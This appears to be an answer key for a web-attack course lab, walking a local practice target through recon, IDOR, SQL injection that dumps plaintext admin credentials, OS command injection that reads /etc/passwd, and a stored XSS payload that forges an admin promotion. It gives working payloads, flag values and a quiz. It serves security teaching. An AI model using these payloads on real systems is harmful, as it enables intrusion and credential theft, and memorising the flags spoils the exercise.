# Answers: Assembling the Pieces — full engagement walkthrough

Course: WEB-200 (Web Attacks with Kali Linux) · Module 13 · Level 200 (OSWA)

Full worked solutions for `lab/README.md`, against the local target on `http://localhost:8080`. This
is written as a mini engagement report, which is itself the lesson. A self-check quiz is at the end.

Planted flag values baked into the running target (verify against your own output):

```
FLAG 1  recon          WEB200-CAP-RECON-5f0ab9c1   (/dev-notes.txt)
FLAG 2  IDOR           WEB200-CAP-IDOR-2d7e4a90    (order 1003)
FLAG 3  SQL injection  WEB200-CAP-SQLI-8c3f16be    (secrets table)
FLAG 4  RCE  (FINAL)   WEB200-CAP-RCE-a41d7e52     (/opt/flag/proof.txt)
FLAG 5  XSS -> action  WEB200-CAP-XSSCSRF-6b9e0d34 (analyst promoted to admin)
```

Recovered admin credentials (via Exercise 3): `admin : S3cur3!Merid1an#2024`.

> Every command targets only the lab container on `127.0.0.1`.

---

## Exercise 0 — Scope and setup

No flag. The deliverable is the habit: a `report.md` with a scope paragraph (target
`http://localhost:8080` only, full testing allowed, everything else out of scope) and an evidence
workflow (Burp project saved, or `curl -v` to files). If you skipped this, do it now — the report in
Exercise 6 depends on notes you take from here on.

---

## Exercise 1 — Recon and mapping (FLAG 1)

Fingerprint and read the landing page source first:

```bash
curl -s -i http://localhost:8080/ | head -20          # headers + a dev comment in the HTML
```

The HTML carries a developer comment pointing at an unauthenticated, sequential orders API and at
`/dev-notes.txt` ("disallowed in robots.txt"). Confirm via `robots.txt`:

```bash
curl -s http://localhost:8080/robots.txt
```
```
User-agent: *
Disallow: /dev-notes.txt
Disallow: /admin
```

`robots.txt` does not hide anything — it advertises the path. Fetch it:

```bash
curl -s http://localhost:8080/dev-notes.txt
```
```
Meridian web platform -- developer notes (REMOVE BEFORE PROD)
- Orders API: GET /api/v1/orders/<id>  (JSON). IDs are sequential integers starting at 1001. No auth.
- Catalogue search at /search?q= still builds SQL by string concat.
- Admin diagnostics page can ping a host for on-call debugging.
- recon marker: WEB200-CAP-RECON-5f0ab9c1
```

**FLAG 1 = `WEB200-CAP-RECON-5f0ab9c1`.**

The two things to carry forward: **(a)** the orders API `/api/v1/orders/<id>` with guessable IDs
(→ Exercise 2), and **(b)** that `/search?q=` builds SQL by concatenation (→ Exercise 3). The
diagnostics note foreshadows Exercise 4. Severity of the leak itself: **Low/Info** in isolation — but
it is the top of the chain, so the report must say so.

---

## Exercise 2 — IDOR (FLAG 2)

The API needs no authentication and IDs are sequential from 1001. Walk them:

```bash
for i in 1001 1002 1003; do echo "== $i =="; curl -s http://localhost:8080/api/v1/orders/$i; echo; done
```

Orders 1001–1002 belong to customer `jmorgan`. Order **1003** belongs to `admin`:

```bash
curl -s http://localhost:8080/api/v1/orders/1003 | jq .
```
```json
{
  "id": 1003,
  "username": "admin",
  "item": "Summit Down Jacket x12",
  "total": "2628.00",
  "note": "INTERNAL: staff bulk order approved by admin. Catalogue search feeds straight into SQL -- flagged for pentest. WEB200-CAP-IDOR-2d7e4a90"
}
```

**FLAG 2 = `WEB200-CAP-IDOR-2d7e4a90`.**

There is no ownership check: any caller reads any order. The note **confirms** the SQLi target
(catalogue search) and that `admin` is the account worth compromising. Severity: **Medium** on its own
(unauthorised read of other users' order data, including a staff account), and a key link in the chain.

---

## Exercise 3 — SQL injection → credential recovery (FLAG 3)

Confirm injection with a single quote; the app returns a verbose error (error-based is available):

```bash
curl -s "http://localhost:8080/search?q=%27" | grep -i "SQL error"
```

The query is `... WHERE name LIKE '%<q>%'`, so you are inside a single-quoted string. Close the
literal, inject a `UNION`, and comment out the trailing `%'`. The `SELECT` exposes **4 columns**
(`id, name, description, price`), so your `UNION SELECT` must also have 4.

Dump the planted marker from the `secrets` table:

```bash
curl -s "http://localhost:8080/search?q=zzz' UNION SELECT id,name,value,null FROM secrets-- " \
  | grep -o "WEB200-CAP-SQLI-[0-9a-f]*"
```
```
WEB200-CAP-SQLI-8c3f16be
```

**FLAG 3 = `WEB200-CAP-SQLI-8c3f16be`.**

Now the chain payload — recover the **admin credentials** from the `users` table:

```bash
curl -s "http://localhost:8080/search?q=zzz' UNION SELECT username,password,role,email FROM users-- " \
  | grep -o "S3cur3[^<]*"
```
```
S3cur3!Merid1an#2024 &mdash; admin &mdash; admin@meridian-outfitters.local
```

Admin creds recovered: **`admin : S3cur3!Merid1an#2024`** (passwords stored in plaintext — a finding
in itself). Optional sqlmap confirmation after doing it by hand:

```bash
sqlmap -u "http://localhost:8080/search?q=1" -p q --batch --technique=U --dump -T users
```

Severity: **High/Critical** — pre-auth SQLi giving full DB read including credentials.

> URL-encode the payload if your client does not (`'`→`%27`, space→`%20`). The `curl` examples above
> rely on the shell passing the raw characters inside the quoted URL; Burp Repeater is cleaner.

---

## Exercise 4 — Admin access → RCE (FLAG 4, FINAL)

Log in with the recovered credentials, keeping the session cookie:

```bash
curl -s -c cookies.txt -d "username=admin&password=S3cur3!Merid1an#2024" \
  http://localhost:8080/login -o /dev/null -w "%{http_code}\n"   # 302 -> success
curl -s -b cookies.txt http://localhost:8080/api/v1/me           # confirms role":"admin"
```

The admin dashboard links to **Network diagnostics**, which runs `ping -c 1 <host>` on your input via
a shell — classic OS command injection (Module 11). Break out with `;` and read the final flag off the
filesystem (it is a file, `/opt/flag/proof.txt`, not a DB value):

```bash
curl -s -b cookies.txt --data-urlencode "host=127.0.0.1; cat /opt/flag/proof.txt" \
  http://localhost:8080/admin/diagnostics | grep -o "WEB200-CAP-RCE-[0-9a-f]*"
```
```
WEB200-CAP-RCE-a41d7e52
```

**FLAG 4 (FINAL OBJECTIVE) = `WEB200-CAP-RCE-a41d7e52`.**

Confirm impact — who do you run as, and what else can you reach?

```bash
curl -s -b cookies.txt --data-urlencode "host=127.0.0.1; id; cat /etc/passwd | head -3" \
  http://localhost:8080/admin/diagnostics
```

**The chain, as one critical finding:** an unauthenticated internet user reads developer notes
(recon) → enumerates the unauthenticated orders API (IDOR) → confirms and exploits SQLi in catalogue
search to recover admin credentials → logs in → achieves command execution via the diagnostics
feature. Severity: **Critical** (pre-auth → RCE). Each link is also reported and remediated
individually.

---

## Exercise 5 — Stored XSS → forced privileged action (FLAG 5)

Confirm the stored-XSS sink. Product reviews are stored and rendered unescaped, including in the admin
moderation page:

```bash
curl -s -d "author=tester&body=<script>alert(1)</script>" http://localhost:8080/product/1 -o /dev/null
curl -s http://localhost:8080/product/1 | grep -o "<script>alert(1)</script>"   # raw markup survives
```

The privileged action with no CSRF token is `POST /admin/promote` with body `username=<name>`, which
sets a user's role to `admin`. Chain them: store a review whose JavaScript, **when it runs in an admin
session**, submits that promotion for the low-privilege `analyst` account.

The attack review (the `|safe` sink means `<script>` executes when the admin loads the page):

```html
<script>
fetch('/admin/promote', {
  method: 'POST',
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: 'username=analyst',
  credentials: 'include'
});
</script>
```

Store it:

```bash
curl -s --data-urlencode 'author=attacker' \
  --data-urlencode "body=<script>fetch('/admin/promote',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'username=analyst',credentials:'include'});</script>" \
  http://localhost:8080/product/1 -o /dev/null
```

Now trigger it **as the admin victim** — load the moderation page in the admin session (you hold it
from Exercise 4). In a browser: log in as admin, open `http://localhost:8080/admin/reviews`; the
script fires and promotes `analyst`. The `curl` equivalent of the browser executing that `fetch` is a
single authenticated POST:

```bash
curl -s -b cookies.txt -d "username=analyst" http://localhost:8080/admin/promote
```

Verify the promotion and collect the flag the app exposes once `analyst` is admin:

```bash
curl -s http://localhost:8080/promotion-status
```
```json
{"analyst_role": "admin", "flag": "WEB200-CAP-XSSCSRF-6b9e0d34"}
```

**FLAG 5 = `WEB200-CAP-XSSCSRF-6b9e0d34`.**

**Why it is a chain, not either bug alone.** Stored XSS alone runs script in the admin's browser, but
the *impact* comes from the state-changing `/admin/promote` endpoint having **no anti-CSRF token** — so
script running in the admin session can forge the privileged request. Fix either link (escape review
output, *or* require a CSRF token on `promote`) and the chain breaks. Severity: **High** (stored XSS in
a privileged context leading to privilege escalation / account takeover).

> *Lab honesty:* a real engagement needs the victim admin to browse to the planted review on their
> own; here you play both attacker and victim because the lab has no live admin browser. The
> vulnerabilities and the chain logic are identical.

---

## Exercise 6 — The findings report (deliverable)

A complete `report.md` covers, at minimum:

- **Executive summary** leading with the critical chain: *"An unauthenticated user can reach full
  command execution on the server by chaining information disclosure, broken access control, and SQL
  injection to recover admin credentials, then abusing an admin diagnostics feature."*
- **Findings summary table** with CVSS-style severities. A defensible rating set:

| # | Finding | Severity | CVSS 3.1 (illustrative) |
|---|---------|----------|--------------------------|
| 1 | Information disclosure (dev notes via robots.txt) | Low / Info | 5.3 `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| 2 | IDOR — unauthenticated orders API | Medium | 6.5 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| 3 | SQL injection in catalogue search | Critical | 9.8 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| 4 | OS command injection (admin diagnostics) | High | 8.8 `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| 5 | Stored XSS + missing CSRF protection → priv-esc | High | 8.0 `AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:N` |
| — | **Chain 1→4 (pre-auth → RCE)** | **Critical** | report as a combined critical finding |

  (Exact scores vary with your justification; the ordering and reasoning are what is graded.)
- **Attack-chain narrative** for FLAG 1→4 and the FLAG 5 chain (reuse the diagrams from `content.md`).
- **Detailed findings** with reproduction, evidence (flag + request), impact, remediation — pull the
  remediations from the Detection and mitigation table in `content.md`.
- **Prioritised recommendations** (parameterise SQL; authorise the orders API; remove the shell call
  from diagnostics; escape review output and add CSRF tokens; strip dev notes from prod).
- **Appendix:** flag chain-of-custody mapping each flag to the request that produced it.

---

## Self-check quiz

1. Why is the information-disclosure finding (FLAG 1) rated Low/Info in isolation but still critical to
   the engagement?
2. The orders API returns other users' data with no login. What single server-side control would close
   the IDOR, and why are UUIDs *not* a sufficient fix on their own?
3. The search query is `... WHERE name LIKE '%<q>%'`. How many columns must your `UNION SELECT` have,
   and why must you comment out the end of the original query?
4. You recovered the admin password in cleartext via SQLi. What one storage change would make the same
   SQLi far less useful to an attacker?
5. In Exercise 4 the final flag was on disk, not in the database. What does that force the attacker to
   achieve, and which earlier flags were prerequisites?
6. Explain why Exercise 5 is a *chain* of two flaws. Which single fix to *either* flaw breaks it?
7. A chain of three "Medium" findings ends in remote code execution. How should the overall risk be
   rated and reported, and why?
8. Give two distinct ways a defender could detect the Exercise 4 command injection — one at the web
   layer and one at the host.
9. Why does "breaking any one link breaks the chain" make defence-in-depth the central lesson of this
   module?
10. What is the single most important thing to put in the executive summary of this report, and who is
    its audience?

### Answers

1. Because severity is contextual: alone it exposes only hints, but it is the **top of the chain** — it
   reveals the orders API and the injectable search parameter, enabling every later step. The report
   rates it Low on its own **and** flags its role in the critical chain.
2. A **server-side authorisation check** on every object access: verify the authenticated session owns
   (or may view) the requested order before returning it. UUIDs only make IDs hard to guess — they do
   not *authorise* access, so a leaked/scraped UUID still works. Unpredictable IDs are defence in
   depth, not the control.
3. **Four** columns (`id, name, description, price`). You comment out the trailing `%'` (with `-- ` or
   `#`) so the injected `UNION` is not broken by the leftover `%'` the developer appended, which would
   otherwise cause a syntax error.
4. Store only **salted, slow password hashes** (bcrypt/argon2). SQLi would then return hashes, not
   usable credentials, forcing an offline crack instead of an immediate admin login.
5. It forces genuine **command execution / file read on the host** (not just DB access) — i.e. the
   command injection. Prerequisites: FLAG 1 (found the injectable search + diagnostics feature),
   FLAG 2 (confirmed admin is the target), FLAG 3 (recovered the admin credentials needed to reach the
   admin-only diagnostics page).
6. Stored XSS runs attacker script in the admin's session; the **missing CSRF token** on
   `/admin/promote` lets that script forge a privileged state change. Fixing *either* — escape review
   output so the script never runs, **or** require a valid anti-CSRF token on the promote endpoint —
   breaks the chain.
7. Rate the **overall risk by the chain's endpoint** — Critical (RCE) — and report it as a combined
   finding *in addition to* each individual finding. The endpoint determines real-world impact; the
   individual findings each need separate remediation.
8. Web layer: a **WAF signature / input monitoring** catching shell metacharacters (`;`, `|`, `$(`) in
   the `host` parameter. Host layer: **process-ancestry/EDR** alerting that the web service process
   spawned a shell or `ping`/`cat` child — high-fidelity and survives WAF evasion.
9. Because the attacker's power comes from **combination**: no single bug here reaches RCE alone.
   Remediating any one link (authorise the API, parameterise the query, de-shell diagnostics) stops the
   full chain even if the others linger — so layered, independent controls are what actually protect
   the app.
10. The **one-sentence risk statement** — that an unauthenticated internet user can chain several
    issues into full server command execution — written in plain language for **leadership / non-
    technical stakeholders**, who decide priority and resourcing.
